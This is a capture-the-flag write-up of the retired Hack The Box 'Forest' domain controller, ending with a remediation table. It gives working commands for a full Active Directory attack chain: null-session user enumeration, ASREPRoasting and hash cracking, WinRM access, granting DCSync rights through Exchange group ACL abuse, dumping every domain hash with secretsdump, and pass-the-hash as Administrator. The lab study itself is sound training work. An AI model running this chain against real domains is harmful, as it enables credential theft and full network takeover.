# HackTheBox — Forest

**Platform:** Hack The Box
**Difficulty:** Easy
**OS:** Windows (Active Directory / Domain Controller)
**Target IP:** 10.10.10.161 *(HTB-assigned, changes per instance)*
**Domain:** `htb.local`
**Skills:** RPC null-session user enumeration, ASREPRoasting, offline hash cracking, BloodHound attack-path analysis, Exchange Windows Permissions group abuse, ACL abuse (`DCSync` rights), DCSync attack

> This box is **retired** on HTB, so this writeup is safe to publish per HTB's content policy. Flag values and credentials have been redacted below — only the method is shown.

## Summary

Forest is an easy-rated Windows Domain Controller that walks through a textbook modern Active Directory attack chain. Anonymous RPC access leaks the full domain user list, one of whom has Kerberos pre-authentication disabled — enabling an ASREPRoasting attack that yields a crackable password hash. That account happens to be a member of the **"Exchange Windows Permissions"** group, which (due to a well-known Microsoft Exchange misconfiguration) holds `WriteDacl` rights over the domain object itself. Abusing that privilege grants a newly created account **`DCSync`** rights, allowing a full dump of every credential in the domain — including the Administrator's.

## Enumeration

### Nmap

A typical Domain Controller port profile was found, including:

```
53/tcp    open  domain       Simple DNS Plus
88/tcp    open  kerberos-sec Microsoft Windows Kerberos
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap         Microsoft Windows Active Directory LDAP (Domain: htb.local)
445/tcp   open  microsoft-ds Windows Server 2016 Standard 14393
464/tcp   open  kpasswd5
3268/tcp  open  ldap
5985/tcp  open  http         (WinRM)
9389/tcp  open  mc-nmf       (.NET Message Framing / AD Web Services)
```

### RPC Null Session — User Enumeration

An anonymous (null session) RPC connection was tested and succeeded:

```bash
rpcclient -U "" -N 10.10.10.161
```

```
rpcclient $> enumdomusers
```

This listed every domain user. After cleaning up the output and removing service/system accounts not relevant here, the following user list was obtained:

```
Administrator
krbtgt
sebastien
lucinda
svc-alfresco
andy
mark
santi
```

## Initial Access

### ASREPRoasting

With a list of valid usernames, an **ASREPRoasting** attack was attempted — this targets accounts that have Kerberos pre-authentication disabled (`UF_DONT_REQUIRE_PREAUTH`), allowing anyone to request (and receive) an AS-REP response for that account **without knowing its password**, which contains data encrypted with a key derived from the account's password hash:

```bash
GetNPUsers.py htb.local/ -usersfile userlist.txt -dc-ip 10.10.10.161 -request
```

Most accounts required pre-authentication as normal, but **`svc-alfresco`** did not, returning a crackable AS-REP hash:

```
$krb5asrep$23$svc-alfresco@HTB.LOCAL:...
```

### Cracking the Hash

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

This recovered the plaintext password:

```
svc-alfresco : s3rvice
```

### Initial Foothold

```bash
evil-winrm -i 10.10.10.161 -u svc-alfresco -p 's3rvice'
```

This provided a WinRM session as **`svc-alfresco`**, and `user.txt` was retrieved.

## Privilege Escalation

### BloodHound Attack Path Analysis

With valid domain credentials, **BloodHound** was used to map out the domain's effective attack paths:

```bash
bloodhound-python -u svc-alfresco -p s3rvice -d htb.local -ns 10.10.10.161 -c all
```

The resulting data (ingested into the BloodHound UI) revealed that `svc-alfresco` belonged to the **"Exchange Windows Permissions"** group. This group is a known, widely-documented Microsoft Exchange misconfiguration risk: by default, it is granted `WriteDacl` permission on the **domain object itself** — meaning any member of this group can modify the domain's access control list, including granting arbitrary rights (such as replication rights used for DCSync) to any account of their choosing.

### Abusing the Exchange Windows Permissions Group

A new domain user was created (since `svc-alfresco`'s own account had restrictions, a clean controlled account made the attack simpler to execute) and added to the privileged group:

```powershell
net group "Exchange Windows Permissions" svc-alfresco /add
net user naruto rasengan123 /add /domain
net group "Exchange Windows Permissions" naruto /add
```

### Granting DCSync Rights via ACL Abuse

With `naruto` now a member of "Exchange Windows Permissions" (and thus holding `WriteDacl` on the domain object), **PowerView** was used to grant `naruto` the specific replication rights needed for a **DCSync** attack (`DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All`):

```powershell
Import-Module .\PowerView.ps1
Add-DomainObjectAcl -PrincipalIdentity naruto -TargetIdentity "DC=htb,DC=local" -Rights DCSync
```

### Exploitation — DCSync

With replication rights granted, Impacket's `secretsdump.py` was used to simulate a Domain Controller replication request, dumping every credential in the domain directly from `naruto`'s now-privileged context:

```bash
secretsdump.py htb.local/naruto:rasengan123@10.10.10.161
```

This returned NTLM hashes for every domain account, including the **Administrator**. Using the Administrator's hash directly (pass-the-hash) or password:

```bash
evil-winrm -i 10.10.10.161 -u Administrator -H <ntlm-hash>
```

`root.txt` was retrieved, confirming full domain compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Anonymous RPC enumeration | Null sessions allowed full domain user enumeration without credentials | Restrict anonymous RPC/SMB enumeration (`RestrictAnonymous`) |
| ASREPRoasting | `svc-alfresco` had Kerberos pre-authentication disabled | Enable Kerberos pre-authentication for all accounts unless there's a specific, well-understood reason not to; monitor for AS-REP requests targeting pre-auth-disabled accounts |
| Weak service account password | `svc-alfresco`'s password was present in common wordlists | Enforce strong, randomly generated passwords for service accounts; consider Group Managed Service Accounts (gMSA) |
| Exchange Windows Permissions over-privilege | Default Exchange installation grants this group `WriteDacl` over the domain object — a long-documented design flaw (and common real-world finding) | Remove or restrict `WriteDacl` rights from "Exchange Windows Permissions" on the domain object where not strictly required; regularly audit ACLs on sensitive AD objects with tools like BloodHound |
| Uncontrolled DCSync rights grant | Any account with `WriteDacl` on the domain object can grant itself (or another account) full replication/DCSync rights | Monitor and alert on changes to the domain object's ACL, and on any account outside the built-in replication groups receiving `DS-Replication-Get-Changes*` rights |

## Tools Used

- `nmap` — port/service scanning
- `rpcclient` — anonymous RPC enumeration
- Impacket (`GetNPUsers.py`, `secretsdump.py`) — ASREPRoasting and DCSync
- John the Ripper — offline Kerberos hash cracking
- `evil-winrm` — WinRM-based remote access
- BloodHound / `bloodhound-python` — attack path mapping
- PowerView — ACL enumeration and abuse (`Add-DomainObjectAcl`)
- Native AD tools (`net group`, `net user`) — group membership manipulation
